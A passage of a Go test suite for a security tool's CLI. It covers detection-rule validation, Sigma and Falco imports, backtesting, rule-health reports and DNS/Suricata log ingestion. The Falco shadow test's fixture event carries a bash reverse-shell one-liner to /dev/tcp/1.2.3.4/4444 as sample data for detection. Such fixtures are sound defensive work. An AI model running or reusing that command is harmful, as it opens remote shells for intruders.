package main

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/detection"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/migrate/wazuh"
	"github.com/lilfrogdev/vulnfrog/internal/models"
)

type dimHarness struct {
	app        *cliApp
	out        bytes.Buffer
	errOut     bytes.Buffer
	configPath string
}

func newDIMHarness(t *testing.T) *dimHarness {
	t.Helper()
	for _, key := range []string{"VULNFROG_URL", "VULNFROG_API_KEY", "VULNFROG_WORKSPACE", "VULNFROG_CLIENT_TLS_MIN_VERSION"} {
		t.Setenv(key, "")
		_ = os.Unsetenv(key)
	}
	t.Setenv("WAZUH_API_PASSWORD", "")
	_ = os.Unsetenv("WAZUH_API_PASSWORD")
	h := &dimHarness{configPath: filepath.Join(t.TempDir(), "config.yaml")}
	h.app = newApp(&h.out, &h.errOut)
	h.app.configPath = h.configPath
	return h
}

func (h *dimHarness) run(args ...string) (int, string, string) {
	h.out.Reset()
	h.errOut.Reset()
	code := h.app.run(args)
	return code, h.out.String(), h.errOut.String()
}

func (h *dimHarness) runStdin(stdin string, args ...string) (int, string, string) {
	prev := h.app.stdin
	h.app.stdin = strings.NewReader(stdin)
	defer func() {
		h.app.stdin = prev
	}()
	return h.run(args...)
}

func dimWriteFile(t *testing.T, path string, data []byte, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", path, err)
	}
	if err := os.WriteFile(path, data, mode); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

func dimGzip(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write(data); err != nil {
		t.Fatalf("gzip write: %v", err)
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("gzip close: %v", err)
	}
	return buf.Bytes()
}

func nativeTestRulesYAML() string {
	return `rules:
  - id: root-actor
    title: Root actor event
    severity: high
    source: logs
    condition:
      field: actor
      op: eq
      value: root
`
}

func TestCLIRulesValidate(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	validPath := filepath.Join(dir, "rules.yaml")
	dimWriteFile(t, validPath, []byte(nativeTestRulesYAML()), 0o600)

	code, out, errOut := h.run("rules", "validate", "--file", validPath, "--json")
	if code != 0 {
		t.Fatalf("valid rules validate code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var res ValidateRulesResponse
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode validate output: %v", err)
	}
	if !res.Valid || res.Format != "yaml" || res.RuleCount != 1 || len(res.Rules) != 1 || res.Rules[0].ID != "root-actor" {
		t.Fatalf("unexpected valid result: %+v", res)
	}
	if len(res.Errors) != 0 {
		t.Fatalf("unexpected errors: %+v", res.Errors)
	}

	code, out, _ = h.run("rules", "validate", "--file", validPath)
	if code != 0 || !strings.Contains(out, "valid: true") || !strings.Contains(out, "rules: 1") {
		t.Fatalf("human valid validate code=%d out=%q", code, out)
	}

	invalidPath := filepath.Join(dir, "invalid.yaml")
	dimWriteFile(t, invalidPath, []byte("rules:\n  - id: broken\n"), 0o600)
	code, out, _ = h.run("rules", "validate", "--file", invalidPath, "--json")
	if code != 1 {
		t.Fatalf("invalid rules validate code=%d want 1 out=%q", code, out)
	}
	requireValidJSON(t, out)
	var invalid ValidateRulesResponse
	if err := json.Unmarshal([]byte(out), &invalid); err != nil {
		t.Fatalf("decode invalid output: %v", err)
	}
	if invalid.Valid || len(invalid.Errors) == 0 {
		t.Fatalf("unexpected invalid result: %+v", invalid)
	}

	sigmaPath := filepath.Join(dir, "sigma.yaml")
	dimWriteFile(t, sigmaPath, []byte(`title: Shell Exec
id: sigma-shell
level: high
logsource:
  category: process_creation
  product: linux
detection:
  selection_img:
    Image|endswith: 'sh'
  condition: selection_img
`), 0o600)
	code, out, _ = h.run("rules", "validate", "--file", sigmaPath, "--format", "sigma", "--json")
	if code != 0 {
		t.Fatalf("sigma validate code=%d out=%q", code, out)
	}
	var sigmaRes ValidateRulesResponse
	if err := json.Unmarshal([]byte(out), &sigmaRes); err != nil {
		t.Fatalf("decode sigma validate: %v", err)
	}
	if !sigmaRes.Valid || sigmaRes.Format != "sigma" || sigmaRes.RuleCount != 1 {
		t.Fatalf("unexpected sigma validation: %+v", sigmaRes)
	}

	badSigmaPath := filepath.Join(dir, "bad-sigma.yaml")
	dimWriteFile(t, badSigmaPath, []byte(`title: Bad Regex
id: sigma-bad-re
level: low
logsource:
  category: process_creation
detection:
  sel:
    CommandLine|re: 'foo.*'
  condition: sel
`), 0o600)
	code, out, _ = h.run("rules", "validate", "--file", badSigmaPath, "--format", "sigma", "--json")
	if code != 1 {
		t.Fatalf("bad sigma validate code=%d want 1 out=%q", code, out)
	}
	requireValidJSON(t, out)
	var badSigma ValidateRulesResponse
	if err := json.Unmarshal([]byte(out), &badSigma); err != nil {
		t.Fatalf("decode bad sigma validate: %v", err)
	}
	if badSigma.Valid || len(badSigma.Diagnostics) == 0 {
		t.Fatalf("bad sigma result missing diagnostics: %+v", badSigma)
	}

	code, _, _ = h.run("rules", "validate", "--file", validPath, "--format", "bogus")
	if code != 2 {
		t.Fatalf("bogus format code=%d want 2", code)
	}
}

func TestCLIRulesImportSigma(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	sigmaPath := filepath.Join(dir, "sigma.yaml")
	dimWriteFile(t, sigmaPath, []byte(`title: Shell Exec
id: sigma-shell
description: shell spawned
level: high
status: test
tags:
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  selection_img:
    Image|endswith: 'sh'
  condition: selection_img
`), 0o600)
	outPath := filepath.Join(dir, "native.yaml")
	code, out, errOut := h.run("rules", "import", "sigma", "--file", sigmaPath, "--out", outPath, "--json")
	if code != 0 {
		t.Fatalf("sigma import code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var res detection.SigmaImportResult
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode sigma import: %v", err)
	}
	if res.Imported != 1 || res.Skipped != 0 || len(res.Rules) != 1 {
		t.Fatalf("unexpected sigma import: %+v", res)
	}
	info, err := os.Stat(outPath)
	if err != nil {
		t.Fatalf("stat native output: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("native output mode=%o want 600", info.Mode().Perm())
	}
	raw, err := os.ReadFile(outPath)
	if err != nil {
		t.Fatalf("read native output: %v", err)
	}
	rules, err := detection.ParseRulesYAML(raw)
	if err != nil || len(rules) != 1 || rules[0].Title != "Shell Exec" {
		t.Fatalf("parse native output rules=%+v err=%v", rules, err)
	}
	code, out, _ = h.run("rules", "validate", "--file", outPath, "--json")
	if code != 0 {
		t.Fatalf("round trip validate code=%d out=%q", code, out)
	}
	requireValidJSON(t, out)
}

func TestCLIRulesImportFalcoShadow(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	falcoPath := filepath.Join(dir, "falco.yaml")
	dimWriteFile(t, falcoPath, []byte(`- rule: Bash Exec
  desc: bash
  condition: proc.name = bash
  output: bash exec
  priority: High
  tags: [mitre_T1059_004]
`), 0o600)
	ts := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	events := []models.RuntimeEvent{
		{ID: "e1", HostID: "h1", Hostname: "host1", Timestamp: ts, Kind: "exec", Comm: "bash", UID: 0, ContainerID: "c1", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
		{ID: "e2", HostID: "h1", Hostname: "host1", Timestamp: ts, Kind: "priv_esc", Comm: "evil", UID: 0, ContainerID: "c1"},
	}
	var eventBuf bytes.Buffer
	for _, ev := range events {
		line, err := json.Marshal(ev)
		if err != nil {
			t.Fatalf("marshal event: %v", err)
		}
		eventBuf.Write(line)
		eventBuf.WriteByte('\n')
	}
	eventsPath := filepath.Join(dir, "events.jsonl")
	dimWriteFile(t, eventsPath, eventBuf.Bytes(), 0o600)

	code, out, errOut := h.run("rules", "import", "falco", "--file", falcoPath, "--json")
	if code != 0 {
		t.Fatalf("falco import code=%d err=%q out=%q", code, errOut, out)
	}
	var importRes detection.FalcoImportResult
	if err := json.Unmarshal([]byte(out), &importRes); err != nil {
		t.Fatalf("decode falco import: %v", err)
	}
	if importRes.Imported != 1 || len(importRes.Rules) != 1 {
		t.Fatalf("unexpected falco import: %+v", importRes)
	}

	outPath := filepath.Join(dir, "falco-native.yaml")
	code, out, errOut = h.run("rules", "import", "falco", "--file", falcoPath, "--shadow", "--events", eventsPath, "--out", outPath, "--json")
	if code != 0 {
		t.Fatalf("falco shadow code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var raw map[string]json.RawMessage
	if err := json.Unmarshal([]byte(out), &raw); err != nil {
		t.Fatalf("decode shadow output: %v", err)
	}
	for _, key := range []string{"events_scanned", "falco_total_hits", "vulnfrog_builtin_hits", "noise_delta", "attack_graph_context", "imported", "skipped"} {
		if _, ok := raw[key]; !ok {
			t.Fatalf("shadow output missing %q: %s", key, out)
		}
	}
	var shadow struct {
		EventsScanned       int                                `json:"events_scanned"`
		FalcoTotalHits      int                                `json:"falco_total_hits"`
		VulnfrogBuiltinHits int                                `json:"vulnfrog_builtin_hits"`
		NoiseDelta          int                                `json:"noise_delta"`
		AttackGraphContext  detection.ShadowAttackGraphSummary `json:"attack_graph_context"`
		Imported            int                                `json:"imported"`
		Skipped             int                                `json:"skipped"`
		Diagnostics         []detection.Diagnostic             `json:"diagnostics"`
	}
	if err := json.Unmarshal([]byte(out), &shadow); err != nil {
		t.Fatalf("decode shadow struct: %v", err)
	}
	if shadow.EventsScanned != 2 || shadow.Imported != 1 || shadow.Skipped != 0 {
		t.Fatalf("unexpected shadow summary: %+v", shadow)
	}
	if shadow.FalcoTotalHits <= 0 || shadow.VulnfrogBuiltinHits <= 0 {
		t.Fatalf("expected hits falco=%d builtin=%d", shadow.FalcoTotalHits, shadow.VulnfrogBuiltinHits)
	}
	if shadow.NoiseDelta != shadow.FalcoTotalHits-shadow.VulnfrogBuiltinHits {
		t.Fatalf("noise delta=%d falco=%d builtin=%d", shadow.NoiseDelta, shadow.FalcoTotalHits, shadow.VulnfrogBuiltinHits)
	}
	if shadow.AttackGraphContext.StageBreakdown[ebpf.StageReverseShell] == 0 {
		t.Fatalf("stage breakdown missing reverse shell attribution: %+v", shadow.AttackGraphContext.StageBreakdown)
	}
	info, err := os.Stat(outPath)
	if err != nil {
		t.Fatalf("stat falco native output: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("falco native output mode=%o want 600", info.Mode().Perm())
	}
	nativeRaw, err := os.ReadFile(outPath)
	if err != nil {
		t.Fatalf("read falco native output: %v", err)
	}
	if rules, err := detection.ParseRulesYAML(nativeRaw); err != nil || len(rules) != 1 {
		t.Fatalf("parse falco native output rules=%+v err=%v", rules, err)
	}

	code, _, errOut = h.run("rules", "import", "falco", "--file", falcoPath, "--shadow", "--json")
	if code != 2 || !strings.Contains(errOut, "--events") {
		t.Fatalf("shadow without events code=%d err=%q", code, errOut)
	}
}

func TestCLIRulesBacktest(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	rulesPath := filepath.Join(dir, "rules.yaml")
	dimWriteFile(t, rulesPath, []byte(nativeTestRulesYAML()), 0o600)
	ts := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	events := []models.SecurityLogEvent{
		{ID: "l1", HostID: "h1", Hostname: "host1", Timestamp: ts, Source: "app", Category: "auth", Actor: "root", Message: "root login"},
		{ID: "l2", HostID: "h1", Hostname: "host1", Timestamp: ts, Source: "app", Category: "auth", Actor: "alice", Message: "user login"},
	}
	var eventBuf bytes.Buffer
	for _, ev := range events {
		line, err := json.Marshal(ev)
		if err != nil {
			t.Fatalf("marshal event: %v", err)
		}
		eventBuf.Write(line)
		eventBuf.WriteByte('\n')
	}
	eventsPath := filepath.Join(dir, "events.jsonl")
	dimWriteFile(t, eventsPath, eventBuf.Bytes(), 0o600)

	code, out, errOut := h.run("rules", "backtest", "--file", rulesPath, "--events", eventsPath, "--json")
	if code != 0 {
		t.Fatalf("local backtest code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var local BacktestRulesResponse
	if err := json.Unmarshal([]byte(out), &local); err != nil {
		t.Fatalf("decode local backtest: %v", err)
	}
	if local.Report.EventsScanned != 2 || local.Report.TotalMatches != 1 || len(local.Report.PerRule) != 1 || local.Report.PerRule[0].HitCount != 1 {
		t.Fatalf("unexpected local backtest: %+v", local)
	}

	var mu sync.Mutex
	var captured BacktestRulesRequest
	var capturedPath, capturedMethod, capturedAuth string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		var req BacktestRulesRequest
		_ = json.Unmarshal(body, &req)
		mu.Lock()
		captured = req
		capturedPath = r.URL.Path
		capturedMethod = r.Method
		capturedAuth = r.Header.Get("Authorization")
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"report":{"events_scanned":5,"parse_errors":0,"truncated":false,"duration_ms":7,"rules_evaluated":1,"total_matches":2,"per_rule":[{"rule_id":"root-actor","title":"Root actor event","severity":"high","hit_count":2,"distinct_hosts":1}]},"diagnostics":[{"severity":"warning","code":"demo","detail":"demo"}]}`)
	}))
	t.Cleanup(srv.Close)
	t.Setenv("VULNFROG_URL", srv.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")
	code, out, errOut = h.run("rules", "backtest", "--file", rulesPath, "--since", "6h", "--host", "h1", "--source", "app", "--max-events", "123", "--json")
	if code != 0 {
		t.Fatalf("server backtest code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var remote BacktestRulesResponse
	if err := json.Unmarshal([]byte(out), &remote); err != nil {
		t.Fatalf("decode server backtest: %v", err)
	}
	if remote.Report.TotalMatches != 2 || len(remote.Diagnostics) != 1 {
		t.Fatalf("unexpected server backtest: %+v", remote)
	}
	mu.Lock()
	reqCopy := captured
	pathCopy, methodCopy, authCopy := capturedPath, capturedMethod, capturedAuth
	mu.Unlock()
	if pathCopy != "/api/v1/rules/backtest" || methodCopy != http.MethodPost || authCopy != "Bearer test-key" {
		t.Fatalf("captured path=%q method=%q auth=%q", pathCopy, methodCopy, authCopy)
	}
	if reqCopy.Format != "yaml" || !strings.Contains(reqCopy.Content, "root-actor") || reqCopy.Since != "6h" || reqCopy.HostID != "h1" || reqCopy.Source != "app" || reqCopy.MaxEvents != 123 || reqCopy.MaxSamples != 0 {
		t.Fatalf("unexpected backtest request: %+v", reqCopy)
	}
}

func TestCLIRulesHealthOfflineAndHub(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	rulesPath := filepath.Join(dir, "health-rules.yaml")
	dimWriteFile(t, rulesPath, []byte(`rules:
  - id: rt-bash
    title: Bash execution
    severity: high
    source: runtime
    condition:
      field: comm
      op: eq
      value: bash
  - id: stale-rule
    title: Never hits
    severity: low
    source: logs
    condition:
      field: actor
      op: eq
      value: nobody
`), 0o600)
	eventsPath := filepath.Join(dir, "events.jsonl")
	dimWriteFile(t, eventsPath, []byte(
		`{"id":"r1","kind":"exec","comm":"bash","host_id":"h1","timestamp":"2026-12-28T12:00:00Z","uid":0}`+"\n"+
			`{"id":"r2","kind":"exec","comm":"curl","host_id":"h1","timestamp":"2026-12-28T12:00:01Z","uid":0}`+"\n",
	), 0o600)

	code, out, errOut := h.run("rules", "health", "--file", rulesPath, "--events", eventsPath, "--allowlist", "bash", "--json")
	if code != 0 {
		t.Fatalf("offline health json code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var offline RulesHealthResponse
	if err := json.Unmarshal([]byte(out), &offline); err != nil {
		t.Fatalf("decode offline health: %v", err)
	}
	rep := offline.Report
	if rep.EventsScanned != 2 || rep.RulesEvaluated != 2 || rep.MatchedEvents != 1 ||
		rep.AllowlistSuppressedCount != 1 || rep.TotalSuppressedCount != 1 || rep.EffectiveAlertCount != 0 ||
		rep.SuppressionUnknownCount != 0 {
		t.Fatalf("unexpected offline health report: %+v", rep)
	}
	if len(rep.ZeroHitStaleRules) != 1 || rep.ZeroHitStaleRules[0] != "stale-rule" {
		t.Fatalf("unexpected stale rules: %v", rep.ZeroHitStaleRules)
	}
	foundExecSignal := false
	for _, kind := range rep.ObservedSignalKinds {
		if kind == "host:exec" {
			foundExecSignal = true
		}
	}
	if !foundExecSignal {
		t.Fatalf("observed signal kinds = %v", rep.ObservedSignalKinds)
	}

	code, out, errOut = h.run("rules", "health", "--file", rulesPath, "--events", eventsPath, "--allowlist", "bash")
	if code != 0 {
		t.Fatalf("offline health table code=%d err=%q out=%q", code, errOut, out)
	}
	for _, want := range []string{
		"events_scanned: 2",
		"rules_evaluated: 2",
		"total_matched_events: 1",
		"allowlist_suppressed: 1",
		"allowlist_suppression_ratio: 1.0000",
		"risk_acceptance_suppressed: 0",
		"risk_acceptance_suppression_ratio: 0.0000",
		"manual_suppressed: 0",
		"suppression_unknown: 0",
		"suppression_ratio: 1.0000",
		"effective_alert_count: 0",
		"zero_hit_stale_rules: stale-rule",
		"rt-bash",
		"ALLOWLIST_RATIO",
		"RISK_ACCEPTANCE_RATIO",
		"MANUAL_RATIO",
		"SUPPRESSION_RATIO",
		"observed_signal_kinds: host:exec",
		"uncovered_observed_signals:",
		"unobserved_signal_kinds:",
		"uncovered_signal_kinds:",
		"unauthorized_signal_kinds: none",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("offline health table missing %q:\n%s", want, out)
		}
	}
	foundRuleRow := false
	for _, line := range strings.Split(out, "\n") {
		if strings.Contains(line, "rt-bash") && strings.HasPrefix(strings.TrimSpace(line), "rt-bash") {
			foundRuleRow = true
			fields := strings.Fields(line)
			n := len(fields)
			if n < 12 || fields[n-5] != "1.0000" || fields[n-4] != "0.0000" || fields[n-3] != "0.0000" || fields[n-2] != "1.0000" {
				t.Fatalf("offline rule row ratios = %v:\n%s", fields, line)
			}
		}
	}
	if !foundRuleRow {
		t.Fatalf("offline health table missing rt-bash row:\n%s", out)
	}

	code, _, errOut = h.run("rules", "health", "--file", rulesPath, "--events", eventsPath, "--allowlist", "/etc/*")
	if code != 2 || !strings.Contains(errOut, "--allowlist") {
		t.Fatalf("invalid allowlist code=%d err=%q", code, errOut)
	}

	var mu sync.Mutex
	var captured RulesHealthRequest
	var capturedPath, capturedMethod, capturedAuth string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		var req RulesHealthRequest
		_ = json.Unmarshal(body, &req)
		mu.Lock()
		captured = req
		capturedPath = r.URL.Path
		capturedMethod = r.Method
		capturedAuth = r.Header.Get("Authorization")
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"report":{"events_scanned":5,"parse_errors":0,"truncated":false,"duration_ms":7,"rules_evaluated":1,"matched_events":2,"allowlist_suppressed_count":1,"risk_acceptance_suppressed_count":0,"manual_suppressed_count":1,"total_suppressed_count":1,"suppression_unknown_count":1,"effective_alert_count":1,"allowlist_suppression_ratio":0.5,"risk_acceptance_suppression_ratio":0,"manual_suppression_ratio":0.5,"suppression_ratio":0.5,"zero_hit_stale_rules":["stale-rule"],"per_rule":[{"rule_id":"root-actor","title":"Root actor event","severity":"high","matched_events":2,"allowlist_suppressed_count":1,"risk_acceptance_suppressed_count":0,"manual_suppressed_count":1,"total_suppressed_count":1,"suppression_unknown_count":1,"effective_alert_count":1,"allowlist_suppression_ratio":0.5,"risk_acceptance_suppression_ratio":0,"manual_suppression_ratio":0.5,"suppression_ratio":0.5,"stale":false}],"observed_signal_kinds":["host:exec"],"uncovered_observed_signals":[],"unobserved_signal_kinds":["log:dns"],"unauthorized_signal_kinds":[],"uncovered_signal_kinds":["log:dns"]},"diagnostics":[{"severity":"warning","code":"demo","detail":"demo"}]}`)
	}))
	t.Cleanup(srv.Close)
	t.Setenv("VULNFROG_URL", srv.URL)
	t.Setenv("VULNFROG_API_KEY", "test-key")

	code, out, errOut = h.run("rules", "health", "--file", rulesPath, "--since", "6h", "--host", "h1", "--source", "auth", "--max-events", "123", "--json")
	if code != 0 {
		t.Fatalf("hub health json code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var remote RulesHealthResponse
	if err := json.Unmarshal([]byte(out), &remote); err != nil {
		t.Fatalf("decode hub health: %v", err)
	}
	if remote.Report.EventsScanned != 5 || remote.Report.MatchedEvents != 2 || remote.Report.EffectiveAlertCount != 1 || len(remote.Diagnostics) != 1 {
		t.Fatalf("unexpected hub health response: %+v", remote)
	}
	mu.Lock()
	reqCopy := captured
	pathCopy, methodCopy, authCopy := capturedPath, capturedMethod, capturedAuth
	mu.Unlock()
	if pathCopy != "/api/v1/rules/health" || methodCopy != http.MethodPost || authCopy != "Bearer test-key" {
		t.Fatalf("captured path=%q method=%q auth=%q", pathCopy, methodCopy, authCopy)
	}
	if reqCopy.Format != "yaml" || !strings.Contains(reqCopy.Content, "rt-bash") || reqCopy.Since != "6h" ||
		reqCopy.HostID != "h1" || reqCopy.Source != "auth" || reqCopy.MaxEvents != 123 || reqCopy.MaxSamples != 0 {
		t.Fatalf("unexpected health request: %+v", reqCopy)
	}

	code, out, errOut = h.run("rules", "health", "--file", rulesPath, "--since", "6h", "--host", "h1", "--source", "auth", "--max-events", "123")
	if code != 0 {
		t.Fatalf("hub health table code=%d err=%q out=%q", code, errOut, out)
	}
	for _, want := range []string{
		"events_scanned: 5",
		"rules_evaluated: 1",
		"total_matched_events: 2",
		"allowlist_suppressed: 1",
		"allowlist_suppression_ratio: 0.5000",
		"risk_acceptance_suppressed: 0",
		"manual_suppressed: 1",
		"suppression_unknown: 1",
		"suppression_ratio: 0.5000",
		"effective_alert_count: 1",
		"zero_hit_stale_rules: stale-rule",
		"root-actor",
		"ALLOWLIST_RATIO",
		"RISK_ACCEPTANCE_RATIO",
		"MANUAL_RATIO",
		"SUPPRESSION_RATIO",
		"observed_signal_kinds: host:exec",
		"uncovered_observed_signals:",
		"unobserved_signal_kinds: log:dns",
		"uncovered_signal_kinds: log:dns",
		"unauthorized_signal_kinds: none",
		"diagnostic: severity=warning code=demo",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("hub health table missing %q:\n%s", want, out)
		}
	}
	foundRootRow := false
	for _, line := range strings.Split(out, "\n") {
		if strings.HasPrefix(strings.TrimSpace(line), "root-actor") {
			foundRootRow = true
			fields := strings.Fields(line)
			n := len(fields)
			if n < 12 || fields[n-5] != "0.5000" || fields[n-4] != "0.0000" || fields[n-3] != "0.5000" || fields[n-2] != "0.5000" {
				t.Fatalf("hub rule row ratios = %v:\n%s", fields, line)
			}
		}
	}
	if !foundRootRow {
		t.Fatalf("hub health table missing root-actor row:\n%s", out)
	}
}

func TestCLIIngestDNSSuricataDryRun(t *testing.T) {
	h := newDIMHarness(t)
	dir := t.TempDir()
	dnsInput := strings.Join([]string{
		`{"T":"2025-12-02T14:22:31.123456Z","QH":"cfg.turbo-gateway.com","QT":"A","QC":"IN","CP":"","IP":"10.0.1.15","Upstream":"https://dns.quad9.net:443/dns-query","Elapsed":14250000,"Result":{}}`,
		`[INFO] {"remote":"10.0.1.15","proto":"udp","name":"cfg.turbo-gateway.com.","type":"A","class":"IN","rcode":"NOERROR","size":62,"duration":"0.001234s"}`,
		`{"__REALTIME_TIMESTAMP":"1764685351123456","_HOSTNAME":"dns01","_PID":"412","SYSLOG_IDENTIFIER":"systemd-resolved","MESSAGE":"Regular transaction 16320 for <cfg.turbo-gateway.com IN A> on scope dns on enp3s0/* now complete with <success> from network (unsigned; non-confidential)."}`,
	}, "\n") + "\n"
	dnsPath := filepath.Join(dir, "dns.jsonl")
	dimWriteFile(t, dnsPath, []byte(dnsInput), 0o600)

	code, out, errOut := h.run("ingest", "--format", "dns", "--input", dnsPath, "--dry-run", "--json")
	if code != 0 {
		t.Fatalf("dns dry run code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var dnsRes struct {
		Format      string   `json:"format"`
		DryRun      bool     `json:"dry_run"`
		Parsed      int      `json:"parsed"`
		ParseErrors int      `json:"parse_errors"`
		Warnings    []string `json:"warnings"`
	}
	if err := json.Unmarshal([]byte(out), &dnsRes); err != nil {
		t.Fatalf("decode dns dry run: %v", err)
	}
	if dnsRes.Format != "dns" || !dnsRes.DryRun || dnsRes.Parsed != 3 || dnsRes.ParseErrors != 0 {
		t.Fatalf("unexpected dns dry run: %+v", dnsRes)
	}
	code, out, errOut = h.run("ingest", "--format", "dns", "--input", dnsPath, "--dry-run")
	if code != 0 || !strings.Contains(out, "format: dns") || !strings.Contains(out, "dry_run: true") || !strings.Contains(out, "parsed: 3") || !strings.Contains(out, "parse_errors: 0") {
		t.Fatalf("dns dry run table code=%d err=%q out=%q", code, errOut, out)
	}

	suricataInput := strings.Join([]string{
		`{"timestamp":"2025-12-02T14:22:31.123456+0000","flow_id":1923374056181492,"in_iface":"enp3s0","vlan":[100],"event_type":"alert","src_ip":"10.0.1.15","src_port":52144,"dest_ip":"203.0.113.10","dest_port":443,"proto":"TCP","app_proto":"tls","host":"sensor-01","alert":{"action":"allowed","gid":1,"signature_id":2031234,"rev":3,"signature":"ET MALWARE Helian C2 Activity","category":"A Network Trojan was detected","severity":1}}`,
		`{"timestamp":"2025-12-02T14:22:32.123456-0700","flow_id":1923374056181493,"event_type":"dns","src_ip":"10.0.1.15","src_port":52145,"dest_ip":"10.0.1.1","dest_port":53,"proto":"UDP","app_proto":"dns","host":"sensor-01","dns":{"type":"query","id":42123,"rrname":"cfg.turbo-gateway.com","rrtype":"A","tx_id":0}}`,
		`{"timestamp":"2025-12-02T14:22:33.500000+0000","flow_id":1923374056181494,"event_type":"tls","src_ip":"10.0.1.15","src_port":52146,"dest_ip":"203.0.113.10","dest_port":443,"proto":"TCP","app_proto":"tls","host":"sensor-01","tls":{"subject":"CN=cfg.turbo-gateway.com","issuerdn":"CN=Example CA","serial":"01A2","fingerprint":"aa:bb","sni":"cfg.turbo-gateway.com","version":"TLS 1.3","ja3":{"hash":"abc123","string":"771,4865-4866"},"ja3s":{"hash":"def456","string":"771,4865"},"notbefore":"2025-11-01T00:00:00Z","notafter":"2026-02-01T00:00:00Z","session_resumed":false}}`,
		`{"timestamp":"2025-12-02T14:22:34.000000+0000","flow_id":1923374056181495,"event_type":"http","src_ip":"10.0.1.15","src_port":52147,"dest_ip":"203.0.113.20","dest_port":80,"proto":"TCP","app_proto":"http","host":"sensor-01","http":{"hostname":"example.com","url":"/api/v1/beacon?id=7","http_user_agent":"Mozilla/5.0","http_content_type":"application/json","http_method":"GET","protocol":"HTTP/1.1","status":200,"length":128}}`,
		`{"timestamp":"2025-12-02T14:22:35.000000+0000","flow_id":1923374056181496,"event_type":"flow","src_ip":"10.0.1.15","src_port":52148,"dest_ip":"203.0.113.10","dest_port":443,"proto":"TCP","app_proto":"tls","host":"sensor-01","flow":{"pkts_toserver":12,"pkts_toclient":9,"bytes_toserver":1840,"bytes_toclient":1296,"start":"2025-12-02T14:22:30.000000+0000","end":"2025-12-02T14:22:35.000000+0000","age":5,"state":"closed","reason":"timeout","alerted":false}}`,
		`{"timestamp":"2025-12-02T14:23:00.000000+0000","event_type":"stats","stats":{"captured":100}}`,
	}, "\n") + "\n"
	suricataPath := filepath.Join(dir, "eve.json")
	dimWriteFile(t, suricataPath, []byte(suricataInput), 0o600)

	code, out, errOut = h.run("ingest", "--format", "suricata", "--input", suricataPath, "--dry-run", "--json")
	if code != 0 {
		t.Fatalf("suricata dry run code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	var suricataRes struct {
		Format      string   `json:"format"`
		DryRun      bool     `json:"dry_run"`
		Parsed      int      `json:"parsed"`
		ParseErrors int      `json:"parse_errors"`
		Warnings    []string `json:"warnings"`
	}
	if err := json.Unmarshal([]byte(out), &suricataRes); err != nil {
		t.Fatalf("decode suricata dry run: %v", err)
	}
	if suricataRes.Format != "suricata" || !suricataRes.DryRun || suricataRes.Parsed != 5 || suricataRes.ParseErrors != 0 {
		t.Fatalf("unexpected suricata dry run: %+v", suricataRes)
	}
	if !strings.Contains(strings.Join(suricataRes.Warnings, " "), "suricata: skipped unsupported event_type stats") {
		t.Fatalf("suricata warnings = %v", suricataRes.Warnings)
	}
	code, out, errOut = h.run("ingest", "--format", "suricata", "--input", suricataPath, "--dry-run")
	if code != 0 || !strings.Contains(out, "format: suricata") || !strings.Contains(out, "dry_run: true") || !strings.Contains(out, "parsed: 5") || !strings.Contains(out, "warning: suricata: skipped unsupported event_type stats") {
		t.Fatalf("suricata dry run table code=%d err=%q out=%q", code, errOut, out)
	}
}

func TestRulesClientValidate(t *testing.T) {
	t.Parallel()
	var mu sync.Mutex
	var body []byte
	var method, path, auth string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		mu.Lock()
		body, method, path, auth = raw, r.Method, r.URL.Path, r.Header.Get("Authorization")
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
